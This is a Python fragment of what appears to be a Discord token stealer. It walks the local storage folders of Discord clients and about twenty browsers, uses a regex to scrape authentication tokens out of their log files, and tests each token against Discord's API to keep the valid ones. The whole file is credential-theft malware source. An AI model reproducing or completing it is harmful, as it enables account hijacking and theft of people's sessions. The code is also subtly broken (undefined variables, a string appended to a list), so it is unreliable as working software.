import os, re, requests, threading
class Collector:
    def __init__(self):
        self.__url_check = "https://discord.com/api/v9/users/@me/guilds"

        self.__browser_path = [
            '_Roaming/Discord/Local Storage/leveldb',
            '_Roaming/Lightcord/Local Storage/leveldb',
            '_Roaming/discordcanary/Local Storage/leveldb',
            '_Roaming/discordptb/Local Storage/leveldb',
            '_Roaming/Opera Software/Opera Stable/Local Storage/leveldb',
            '_Roaming/Opera Software/Opera GX Stable/Local Storage/leveldb',
            '_Local/Amigo/User Data/Local Storage/leveldb',
            '_Local/Torch/User Data/Local Storage/leveldb',
            '_Local/Kometa/User Data/Local Storage/leveldb',
            '_Local/Orbitum/User Data/Local Storage/leveldb',
            '_Local/CentBrowser/User Data/Local Storage/leveldb',
            '_Local/7Star/7Star/User Data/Local Storage/leveldb',
            '_Local/Sputnik/Sputnik/User Data/Local Storage/leveldb',
            '_Local/Vivaldi/User Data/Default/Local Storage/leveldb',
            '_Local/Google/Chrome SxS/User Data/Local Storage/leveldb',
            '_Local/Epic Privacy Browser/User Data/Local Storage/leveldb',
            '_Local/Google/Chrome/User Data/Default/Local Storage/leveldb',
            '_Local/uCozMedia/Uran/User Data/Default/Local Storage/leveldb',
            '_Local/Microsoft/Edge/User Data/Default/Local Storage/leveldb',
            '_Local/Yandex/YandexBrowser/User Data/Default/Local Storage/leveldb',
            '_Local/Opera Software/Opera Neon/User Data/Default/Local Storage/leveldb',
            '_Local/BraveSoftware/Brave-Browser/User Data/Default/Local Storage/leveldb'
        ]

    def __get_tokens(self):
        tokens = []
        
        threading.Thread(target=self.__browser._get_tokens_firefox, args=(tokens,)).start()

        for path in self.__browser_path:
            path = path.replace("_Local", local).replace('_Roaming', roaming)

            if os.path.exists(path):
                for filename in os.listdir(path):
                    if not filename.endswith(".log") and not filename.endswith(".ldb"):
                        continue
                    else:
                        for line in [i.strip() for i in open(f"{path}\\{filename}", errors="ignore").readlines() if i.strip()]:
                            for token in re.findall(r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}', line):
                                tokens.append(token)
        return set(tokens)

    def __check_tokens(self, tokens):
        valid_tokens = []

        for token in tokens:
            try:
                result = requests.get(self.__url_check, headers = {
                        "Authorization": token
                })
                if result.status_code == 200:
                    valid_tokens += f"{token}\n"
            except:
                pass
        return valid_tokens

